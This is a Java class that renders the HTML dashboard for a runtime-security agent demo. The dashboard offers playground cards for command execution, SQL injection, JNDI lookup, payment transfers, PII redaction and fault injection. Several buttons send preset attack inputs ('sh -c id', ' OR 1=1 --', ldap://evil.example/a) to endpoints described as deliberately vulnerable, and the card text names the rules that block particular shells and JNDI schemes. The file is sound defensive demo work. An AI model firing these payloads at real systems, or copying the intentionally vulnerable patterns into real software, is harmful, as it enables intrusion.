package io.byterules.demo.web;

import io.byterules.bootstrap.AgentStatus;
import io.byterules.demo.bundle.BundleDescriptor;
import io.byterules.demo.service.ServiceOutcome;

import java.time.Instant;
import java.time.ZoneOffset;
import java.time.format.DateTimeFormatter;
import java.util.List;

public final class HtmlRenderer {

    private static final DateTimeFormatter TS_FORMAT =
            DateTimeFormatter.ofPattern("yyyy-MM-dd HH:mm:ss 'UTC'").withZone(ZoneOffset.UTC);

    public String renderDashboard(
            AgentStatus status,
            boolean testModeEnabled,
            List<BundleDescriptor> bundles,
            List<String> auditEntries,
            String statusFeedback) {
        StringBuilder sb = new StringBuilder();
        sb.append("<!DOCTYPE html>\n")
                .append("<html lang='en'>\n")
                .append("<head>\n")
                .append("  <meta charset='UTF-8'>\n")
                .append("  <meta name='viewport' content='width=device-width, initial-scale=1.0'>\n")
                .append("  <title>ByteRules Interactive Demo</title>\n")
                .append("  <script src='/static/htmx.min.js'></script>\n")
                .append("  <style>\n")
                .append(CSS)
                .append("  </style>\n")
                .append("</head>\n")
                .append("<body>\n")
                .append("<header class='topbar'>\n")
                .append("  <div class='container topbar-inner'>\n")
                .append("    <div>\n")
                .append("      <h1>ByteRules Interactive Demo</h1>\n")
                .append("      <p class='subtitle'>Runtime Security, Policy Enforcement, Exit Injection &amp; Hot-Reload Playground</p>\n")
                .append("    </div>\n")
                .append("    <div class='topbar-links'>\n")
                .append("      <span class='pill'>Java 8+</span>\n")
                .append("      <span class='pill'>HTMX 2</span>\n")
                .append("    </div>\n")
                .append("  </div>\n")
                .append("</header>\n")
                .append("<main class='container'>\n");

        sb.append(renderStatusPanel(status, testModeEnabled, bundles, statusFeedback));

        sb.append("  <section class='section-grid'>\n")
                .append("    <div class='playground-col'>\n")
                .append("      <h2 class='section-title'>Interactive Vulnerability &amp; Policy Playground</h2>\n")
                .append("      <div class='cards-grid'>\n")
                .append(renderCommandCard())
                .append(renderSqlCard())
                .append(renderJndiCard())
                .append(renderTransferCard())
                .append(renderCustomerCard())
                .append(renderChaosCard())
                .append("      </div>\n")
                .append("    </div>\n")
                .append("    <div class='audit-col'>\n")
                .append(renderAuditPanel(auditEntries))
                .append("    </div>\n")
                .append("  </section>\n")
                .append("</main>\n")
                .append("</body>\n")
                .append("</html>\n");
        return sb.toString();
    }

    public String renderStatusPanel(
            AgentStatus status,
            boolean testModeEnabled,
            List<BundleDescriptor> bundles,
            String feedback) {
        StringBuilder sb = new StringBuilder();
        sb.append("<section id='status-panel' class='panel status-panel'>\n");
        sb.append("  <div class='panel-header'>\n");
        sb.append("    <div class='status-badges'>\n");
        sb.append("      <h2>Agent &amp; Bundle Status</h2>\n");
        if (status.isActive()) {
            sb.append("      <span class='badge badge-ok'>AGENT ACTIVE</span>\n");
        } else {
            sb.append("      <span class='badge badge-warn'>AGENT INACTIVE (UNPROTECTED)</span>\n");
        }
        if (testModeEnabled) {
            sb.append("      <span class='badge badge-info'>TEST MODE: ON</span>\n");
        } else {
            sb.append("      <span class='badge badge-muted'>TEST MODE: OFF</span>\n");
        }
        sb.append("    </div>\n");
        sb.append("    <div class='header-actions'>\n");
        sb.append("      <button type='button' class='btn btn-secondary' ")
                .append("hx-get='/partials/status' hx-target='#status-panel' hx-swap='outerHTML'>Refresh</button>\n");
        sb.append("      <button type='button' class='btn btn-primary' ")
                .append("hx-post='/api/agent/reload' hx-target='#status-panel' hx-swap='outerHTML'>Reload Now (JMX)</button>\n");
        sb.append("    </div>\n");
        sb.append("  </div>\n");

        sb.append("  <div class='metrics-row'>\n");
        sb.append(metricBox("Active Bundles", Integer.toString(status.getActiveBundleCount())));
        sb.append(metricBox("Active Rules", Integer.toString(status.getActiveRuleCount())));
        sb.append(metricBox("Retransformations", Long.toString(status.getRetransformationCount())));
        String lastReload;
        if (status.getLastReloadEpochMillis() > 0L) {
            lastReload = TS_FORMAT.format(Instant.ofEpochMilli(status.getLastReloadEpochMillis()));
        } else {
            lastReload = "Never";
        }
        sb.append(metricBox("Last Reload", lastReload));
        sb.append("  </div>\n");

        if (!status.isLastReloadSuccess() && status.getLastReloadError() != null) {
            sb.append("  <div class='alert alert-error'>Last reload error: ")
                    .append(escapeHtml(status.getLastReloadError()))
                    .append("</div>\n");
        }
        if (feedback != null && !feedback.trim().isEmpty()) {
            sb.append("  <div class='alert alert-info'>")
                    .append(escapeHtml(feedback))
                    .append("</div>\n");
        }

        sb.append("  <div class='bundle-list'>\n");
        if (bundles == null || bundles.isEmpty()) {
            sb.append("    <p class='muted'>No bundles discovered.</p>\n");
        } else {
            for (BundleDescriptor bundle : bundles) {
                sb.append("    <div class='bundle-card'>\n");
                sb.append("      <div class='bundle-meta'>\n");
                sb.append("        <div class='bundle-title-row'>\n");
                sb.append("          <strong>").append(escapeHtml(bundle.getName())).append("</strong>\n");
                sb.append("          <span class='code-tag'>").append(escapeHtml(bundle.getDirectoryName())).append("</span>\n");
                if (bundle.isEnabled()) {
                    sb.append("          <span class='badge badge-ok'>ENABLED</span>\n");
                } else {
                    sb.append("          <span class='badge badge-muted'>DISABLED</span>\n");
                }
                if ("TEST".equalsIgnoreCase(bundle.getDefaultMode())) {
                    sb.append("          <span class='badge badge-info'>TEST</span>\n");
                }
                sb.append("        </div>\n");
                sb.append("        <p class='bundle-desc'>").append(escapeHtml(bundle.getDescription())).append("</p>\n");
                sb.append("        <p class='bundle-sub'>ID: <code>").append(escapeHtml(bundle.getId()))
                        .append("</code> &middot; v").append(escapeHtml(bundle.getVersion()))
                        .append(" &middot; ").append(bundle.getRuleCount()).append(" rule(s)</p>\n");
                sb.append("      </div>\n");
                sb.append("      <div class='bundle-actions'>\n");
                String buttonLabel;
                String buttonClass;
                if (bundle.isEnabled()) {
                    buttonLabel = "Disable";
                    buttonClass = "btn btn-danger-outline";
                } else {
                    buttonLabel = "Enable";
                    buttonClass = "btn btn-success-outline";
                }
                sb.append("        <button type='button' class='").append(buttonClass).append("' ")
                        .append("hx-post='/api/bundles/toggle' ")
                        .append("hx-vals='{\"bundle\":\"").append(escapeHtml(bundle.getDirectoryName())).append("\"}' ")
                        .append("hx-target='#status-panel' hx-swap='outerHTML'>")
                        .append(buttonLabel)
                        .append("</button>\n");
                sb.append("      </div>\n");
                sb.append("    </div>\n");
            }
        }
        sb.append("  </div>\n");
        sb.append("</section>\n");
        return sb.toString();
    }

    public String renderAuditPanel(List<String> auditEntries) {
        StringBuilder sb = new StringBuilder();
        sb.append("<section id='audit-panel' class='panel audit-panel' ")
                .append("hx-get='/partials/audit' hx-trigger='every 2s' hx-swap='outerHTML'>\n");
        sb.append("  <div class='panel-header'>\n");
        sb.append("    <h2>Live Audit Feed</h2>\n");
        sb.append("    <button type='button' class='btn btn-secondary' ")
                .append("hx-post='/api/audit/clear' hx-target='#audit-panel' hx-swap='outerHTML'>Clear</button>\n");
        sb.append("  </div>\n");
        sb.append("  <p class='muted small'>Polled every 2s via HTMX from <code>RuleDispatcher.setAuditSink(...)</code></p>\n");
        sb.append("  <div class='audit-feed'>\n");
        if (auditEntries == null || auditEntries.isEmpty()) {
            sb.append("    <div class='audit-empty'>No audit events recorded yet. Trigger a scenario on the left.</div>\n");
        } else {
            for (String entry : auditEntries) {
                sb.append("    <div class='audit-entry'>").append(escapeHtml(entry)).append("</div>\n");
            }
        }
        sb.append("  </div>\n");
        sb.append("</section>\n");
        return sb.toString();
    }

    public String renderOutcome(ServiceOutcome outcome) {
        String badgeClass;
        if (outcome.getStatus() == ServiceOutcome.Status.BLOCKED) {
            badgeClass = "badge badge-blocked";
        } else if (outcome.getStatus() == ServiceOutcome.Status.FAULT) {
            badgeClass = "badge badge-fault";
        } else if (outcome.getStatus() == ServiceOutcome.Status.ERROR) {
            badgeClass = "badge badge-error";
        } else {
            badgeClass = "badge badge-allowed";
        }

        StringBuilder sb = new StringBuilder();
        sb.append("<div class='outcome-box'>\n");
        sb.append("  <div class='outcome-head'>\n");
        sb.append("    <span class='").append(badgeClass).append("'>")
                .append(escapeHtml(outcome.getStatus().name())).append("</span>\n");
        sb.append("    <strong>").append(escapeHtml(outcome.getTitle())).append("</strong>\n");
        sb.append("  </div>\n");
        if (!outcome.getDetail().isEmpty()) {
            sb.append("  <p class='outcome-detail'>").append(escapeHtml(outcome.getDetail())).append("</p>\n");
        }
        if (!outcome.getOutput().isEmpty()) {
            sb.append("  <pre class='outcome-pre'>").append(escapeHtml(outcome.getOutput())).append("</pre>\n");
        }
        sb.append("</div>\n");
        return sb.toString();
    }

    private static String renderCommandCard() {
        return "<article class='card'>\n"
                + "  <h3>1. Command Execution (RCE)</h3>\n"
                + "  <p class='card-sub'>Calls <code>ProcessBuilder.start()</code>. Rule <code>block-shell-exec</code> blocks <code>sh</code>/<code>bash</code>/<code>cmd</code>/<code>powershell</code>.</p>\n"
                + "  <form hx-post='/api/command' hx-target='#command-result' hx-swap='innerHTML'>\n"
                + "    <label class='field-label'>Command</label>\n"
                + "    <input type='text' name='command' value='echo hello' class='input'>\n"
                + "    <div class='btn-row'>\n"
                + "      <button type='submit' class='btn btn-primary'>Run Command</button>\n"
                + "      <button type='button' class='btn btn-secondary' hx-post='/api/command' hx-vals='{\"command\":\"echo hello\"}' hx-target='#command-result' hx-swap='innerHTML'>Safe: echo hello</button>\n"
                + "      <button type='button' class='btn btn-danger-outline' hx-post='/api/command' hx-vals='{\"command\":\"sh -c id\"}' hx-target='#command-result' hx-swap='innerHTML'>Attack: sh -c id</button>\n"
                + "    </div>\n"
                + "  </form>\n"
                + "  <div id='command-result' class='result-slot'></div>\n"
                + "</article>\n";
    }

    private static String renderSqlCard() {
        return "<article class='card'>\n"
                + "  <h3>2. SQL Injection (H2)</h3>\n"
                + "  <p class='card-sub'>Executes concatenated SQL via <code>Statement.executeQuery()</code>. Rule <code>audit-suspicious-sql</code> audits injection patterns.</p>\n"
                + "  <form hx-post='/api/sql' hx-target='#sql-result' hx-swap='innerHTML'>\n"
                + "    <label class='field-label'>Username Lookup</label>\n"
                + "    <input type='text' name='username' value='alice' class='input'>\n"
                + "    <div class='btn-row'>\n"
                + "      <button type='submit' class='btn btn-primary'>Run Query</button>\n"
                + "      <button type='button' class='btn btn-secondary' hx-post='/api/sql' hx-vals='{\"username\":\"alice\"}' hx-target='#sql-result' hx-swap='innerHTML'>Safe: alice</button>\n"
                + "      <button type='button' class='btn btn-danger-outline' hx-post='/api/sql' hx-vals='{\"username\":\"\u0027 OR 1=1 --\"}' hx-target='#sql-result' hx-swap='innerHTML'>Attack: &apos; OR 1=1 --</button>\n"
                + "    </div>\n"
                + "  </form>\n"
                + "  <div id='sql-result' class='result-slot'></div>\n"
                + "</article>\n";
    }

    private static String renderJndiCard() {
        return "<article class='card'>\n"
                + "  <h3>3. JNDI Lookup (Log4Shell-style)</h3>\n"
                + "  <p class='card-sub'>Calls <code>InitialContext.lookup()</code>. Rule <code>block-remote-jndi</code> blocks <code>ldap://</code>, <code>ldaps://</code>, and <code>rmi://</code>.</p>\n"
                + "  <form hx-post='/api/jndi' hx-target='#jndi-result' hx-swap='innerHTML'>\n"
                + "    <label class='field-label'>JNDI Name / URL</label>\n"
                + "    <input type='text' name='name' value='java:comp/env/demo' class='input'>\n"
                + "    <div class='btn-row'>\n"
                + "      <button type='submit' class='btn btn-primary'>Lookup</button>\n"
                + "      <button type='button' class='btn btn-secondary' hx-post='/api/jndi' hx-vals='{\"name\":\"java:comp/env/demo\"}' hx-target='#jndi-result' hx-swap='innerHTML'>Safe: java:comp/env/demo</button>\n"
                + "      <button type='button' class='btn btn-danger-outline' hx-post='/api/jndi' hx-vals='{\"name\":\"ldap://evil.example/a\"}' hx-target='#jndi-result' hx-swap='innerHTML'>Attack: ldap://evil.example/a</button>\n"
                + "    </div>\n"
                + "  </form>\n"
                + "  <div id='jndi-result' class='result-slot'></div>\n"
                + "</article>\n";
    }

    private static String renderTransferCard() {
        return "<article class='card'>\n"
                + "  <h3>4. Payment Transfer (RuleContext)</h3>\n"
                + "  <p class='card-sub'>Opens <code>RuleContext</code> with user &amp; role. Rule <code>block-unapproved-transfer</code> blocks &gt; $1000 unless <code>role == ADMIN</code>.</p>\n"
                + "  <form hx-post='/api/transfer' hx-target='#transfer-result' hx-swap='innerHTML'>\n"
                + "    <div class='two-col'>\n"
                + "      <div>\n"
                + "        <label class='field-label'>User / Role</label>\n"
                + "        <select name='principal' class='input'>\n"
                + "          <option value='alice:USER'>alice (USER)</option>\n"
                + "          <option value='bob:ADMIN'>bob (ADMIN)</option>\n"
                + "        </select>\n"
                + "      </div>\n"
                + "      <div>\n"
                + "        <label class='field-label'>Amount ($)</label>\n"
                + "        <input type='number' step='0.01' name='amount' value='2500' class='input'>\n"
                + "      </div>\n"
                + "    </div>\n"
                + "    <label class='field-label'>Recipient</label>\n"
                + "    <input type='text' name='recipient' value='acme-corp' class='input'>\n"
                + "    <div class='btn-row'>\n"
                + "      <button type='submit' class='btn btn-primary'>Submit Transfer</button>\n"
                + "      <button type='button' class='btn btn-secondary' hx-post='/api/transfer' hx-vals='{\"principal\":\"alice:USER\",\"amount\":\"500\",\"recipient\":\"acme-corp\"}' hx-target='#transfer-result' hx-swap='innerHTML'>$500 (USER)</button>\n"
                + "      <button type='button' class='btn btn-danger-outline' hx-post='/api/transfer' hx-vals='{\"principal\":\"alice:USER\",\"amount\":\"2500\",\"recipient\":\"acme-corp\"}' hx-target='#transfer-result' hx-swap='innerHTML'>$2500 (USER)</button>\n"
                + "      <button type='button' class='btn btn-secondary' hx-post='/api/transfer' hx-vals='{\"principal\":\"bob:ADMIN\",\"amount\":\"2500\",\"recipient\":\"acme-corp\"}' hx-target='#transfer-result' hx-swap='innerHTML'>$2500 (ADMIN)</button>\n"
                + "    </div>\n"
                + "  </form>\n"
                + "  <div id='transfer-result' class='result-slot'></div>\n"
                + "</article>\n";
    }

    private static String renderCustomerCard() {
        return "<article class='card'>\n"
                + "  <h3>5. Customer Profile (EXIT PII Redaction)</h3>\n"
                + "  <p class='card-sub'>Calls <code>CustomerService.getCustomerProfile()</code>. Rule <code>redact-pii-on-exit</code> masks SSN via <code>ctx.setReturnValue()</code>.</p>\n"
                + "  <form hx-post='/api/customer' hx-target='#customer-result' hx-swap='innerHTML'>\n"
                + "    <label class='field-label'>Customer ID</label>\n"
                + "    <select name='customerId' class='input'>\n"
                + "      <option value='cust-1001'>cust-1001 (Alice Mercer)</option>\n"
                + "      <option value='cust-1002'>cust-1002 (Bob Vance)</option>\n"
                + "    </select>\n"
                + "    <div class='btn-row'>\n"
                + "      <button type='submit' class='btn btn-primary'>Fetch Profile</button>\n"
                + "    </div>\n"
                + "  </form>\n"
                + "  <div id='customer-result' class='result-slot'></div>\n"
                + "</article>\n";
    }

    private static String renderChaosCard() {
        return "<article class='card'>\n"
                + "  <h3>6. Chaos Fault Injection (TEST Mode)</h3>\n"
                + "  <p class='card-sub'>Calls <code>PaymentService.checkGatewayHealth()</code>. Rule <code>inject-service-timeout</code> is dormant unless <code>-Dbyterules.test.enabled=true</code>.</p>\n"
                + "  <div class='btn-row'>\n"
                + "    <button type='button' class='btn btn-primary' hx-post='/api/chaos' hx-target='#chaos-result' hx-swap='innerHTML'>Check Gateway Health</button>\n"
                + "  </div>\n"
                + "  <div id='chaos-result' class='result-slot'></div>\n"
                + "</article>\n";
    }

    private static String metricBox(String label, String value) {
        return "<div class='metric-box'><span class='metric-label'>"
                + escapeHtml(label)
                + "</span><strong class='metric-value'>"
                + escapeHtml(value)
                + "</strong></div>\n";
    }

    public static String escapeHtml(String text) {
        if (text == null) {
            return "";
        }
        StringBuilder out = new StringBuilder(text.length());
        for (int i = 0; i < text.length(); i++) {
            char ch = text.charAt(i);
            if (ch == '&') {
                out.append("&amp;");
            } else if (ch == '<') {
                out.append("&lt;");
            } else if (ch == '>') {
                out.append("&gt;");
            } else if (ch == '"') {
                out.append("&quot;");
            } else if (ch == '\'') {
                out.append("&#39;");
            } else {
                out.append(ch);
            }
        }
        return out.toString();
    }

    private static final String CSS =
            "* { box-sizing: border-box; }\n"
            + "body { margin: 0; font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; background: #0f172a; color: #e2e8f0; line-height: 1.5; }\n"
            + "code { font-family: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace; background: #1e293b; padding: 0.1rem 0.35rem; border-radius: 4px; font-size: 0.85em; color: #93c5fd; }\n"
            + ".container { max-width: 1320px; margin: 0 auto; padding: 0 1.25rem; }\n"
            + ".topbar { background: #111827; border-bottom: 1px solid #1e293b; padding: 1rem 0; margin-bottom: 1.25rem; }\n"
            + ".topbar-inner { display: flex; justify-content: space-between; align-items: center; gap: 1rem; flex-wrap: wrap; }\n"
            + ".topbar h1 { margin: 0; font-size: 1.4rem; color: #f8fafc; }\n"
            + ".subtitle { margin: 0.2rem 0 0; color: #94a3b8; font-size: 0.9rem; }\n"
            + ".topbar-links { display: flex; gap: 0.5rem; }\n"
            + ".pill { background: #1e293b; border: 1px solid #334155; color: #cbd5e1; border-radius: 999px; padding: 0.2rem 0.7rem; font-size: 0.8rem; }\n"
            + ".panel { background: #111827; border: 1px solid #1e293b; border-radius: 10px; padding: 1rem 1.15rem; margin-bottom: 1.25rem; }\n"
            + ".panel-header { display: flex; justify-content: space-between; align-items: center; gap: 0.75rem; flex-wrap: wrap; margin-bottom: 0.85rem; }\n"
            + ".panel-header h2 { margin: 0; font-size: 1.1rem; color: #f8fafc; }\n"
            + ".status-badges { display: flex; align-items: center; gap: 0.6rem; flex-wrap: wrap; }\n"
            + ".header-actions { display: flex; gap: 0.5rem; }\n"
            + ".metrics-row { display: grid; grid-template-columns: repeat(auto-fit, minmax(160px, 1fr)); gap: 0.75rem; margin-bottom: 1rem; }\n"
            + ".metric-box { background: #0b1220; border: 1px solid #1e293b; border-radius: 8px; padding: 0.65rem 0.85rem; display: flex; flex-direction: column; }\n"
            + ".metric-label { font-size: 0.75rem; color: #94a3b8; text-transform: uppercase; letter-spacing: 0.04em; }\n"
            + ".metric-value { font-size: 1.05rem; color: #f8fafc; margin-top: 0.15rem; }\n"
            + ".bundle-list { display: grid; grid-template-columns: repeat(auto-fit, minmax(300px, 1fr)); gap: 0.75rem; }\n"
            + ".bundle-card { background: #0b1220; border: 1px solid #1e293b; border-radius: 8px; padding: 0.8rem; display: flex; justify-content: space-between; align-items: flex-start; gap: 0.75rem; }\n"
            + ".bundle-title-row { display: flex; align-items: center; gap: 0.45rem; flex-wrap: wrap; margin-bottom: 0.25rem; }\n"
            + ".bundle-desc { margin: 0.2rem 0; font-size: 0.85rem; color: #cbd5e1; }\n"
            + ".bundle-sub { margin: 0; font-size: 0.78rem; color: #94a3b8; }\n"
            + ".code-tag { font-family: monospace; font-size: 0.75rem; color: #93c5fd; background: #1e293b; padding: 0.1rem 0.4rem; border-radius: 4px; }\n"
            + ".section-grid { display: grid; grid-template-columns: 2fr 1fr; gap: 1.25rem; align-items: start; margin-bottom: 2rem; }\n"
            + "@media (max-width: 980px) { .section-grid { grid-template-columns: 1fr; } }\n"
            + ".section-title { margin: 0 0 0.75rem; font-size: 1.1rem; color: #f8fafc; }\n"
            + ".cards-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(320px, 1fr)); gap: 1rem; }\n"
            + ".card { background: #111827; border: 1px solid #1e293b; border-radius: 10px; padding: 1rem; }\n"
            + ".card h3 { margin: 0 0 0.35rem; font-size: 1rem; color: #f8fafc; }\n"
            + ".card-sub { margin: 0 0 0.8rem; font-size: 0.84rem; color: #94a3b8; }\n"
            + ".field-label { display: block; font-size: 0.78rem; color: #cbd5e1; margin-bottom: 0.25rem; }\n"
            + ".input { width: 100%; background: #0b1220; color: #f8fafc; border: 1px solid #334155; border-radius: 6px; padding: 0.45rem 0.6rem; margin-bottom: 0.6rem; font-size: 0.9rem; }\n"
            + ".two-col { display: grid; grid-template-columns: 1fr 1fr; gap: 0.6rem; }\n"
            + ".btn-row { display: flex; flex-wrap: wrap; gap: 0.45rem; }\n"
            + ".btn { cursor: pointer; border-radius: 6px; padding: 0.42rem 0.75rem; font-size: 0.82rem; font-weight: 600; border: 1px solid transparent; }\n"
            + ".btn-primary { background: #2563eb; color: #fff; }\n"
            + ".btn-primary:hover { background: #1d4ed8; }\n"
            + ".btn-secondary { background: #1e293b; color: #e2e8f0; border-color: #334155; }\n"
            + ".btn-secondary:hover { background: #334155; }\n"
            + ".btn-danger-outline { background: transparent; color: #fca5a5; border-color: #ef4444; }\n"
            + ".btn-danger-outline:hover { background: rgba(239, 68, 68, 0.15); }\n"
            + ".btn-success-outline { background: transparent; color: #86efac; border-color: #22c55e; }\n"
            + ".btn-success-outline:hover { background: rgba(34, 197, 94, 0.15); }\n"
            + ".badge { display: inline-block; font-size: 0.72rem; font-weight: 700; padding: 0.15rem 0.5rem; border-radius: 999px; letter-spacing: 0.03em; }\n"
            + ".badge-ok, .badge-allowed { background: #14532d; color: #86efac; }\n"
            + ".badge-warn { background: #78350f; color: #fde68a; }\n"
            + ".badge-blocked, .badge-error { background: #7f1d1d; color: #fca5a5; }\n"
            + ".badge-fault { background: #581c87; color: #e9d5ff; }\n"
            + ".badge-info { background: #1e3a8a; color: #93c5fd; }\n"
            + ".badge-muted { background: #1e293b; color: #94a3b8; }\n"
            + ".alert { padding: 0.55rem 0.75rem; border-radius: 6px; font-size: 0.85rem; margin-bottom: 0.75rem; }\n"
            + ".alert-error { background: #450a0a; border: 1px solid #991b1b; color: #fecaca; }\n"
            + ".alert-info { background: #172554; border: 1px solid #1d4ed8; color: #bfdbfe; }\n"
            + ".result-slot { margin-top: 0.75rem; }\n"
            + ".outcome-box { background: #0b1220; border: 1px solid #1e293b; border-radius: 8px; padding: 0.7rem; }\n"
            + ".outcome-head { display: flex; align-items: center; gap: 0.5rem; flex-wrap: wrap; }\n"
            + ".outcome-detail { margin: 0.35rem 0 0; font-size: 0.83rem; color: #cbd5e1; }\n"
            + ".outcome-pre { margin: 0.45rem 0 0; background: #020617; border: 1px solid #1e293b; border-radius: 6px; padding: 0.55rem; font-size: 0.8rem; color: #e2e8f0; white-space: pre-wrap; word-break: break-word; }\n"
            + ".audit-feed { max-height: 540px; overflow-y: auto; display: flex; flex-direction: column; gap: 0.45rem; }\n"
            + ".audit-entry { background: #0b1220; border-left: 3px solid #38bdf8; padding: 0.45rem 0.6rem; border-radius: 4px; font-family: ui-monospace, monospace; font-size: 0.78rem; color: #e2e8f0; word-break: break-word; }\n"
            + ".audit-empty { color: #64748b; font-size: 0.85rem; padding: 0.75rem 0; }\n"
            + ".muted { color: #94a3b8; }\n"
            + ".small { font-size: 0.8rem; margin-top: 0; }\n";
}
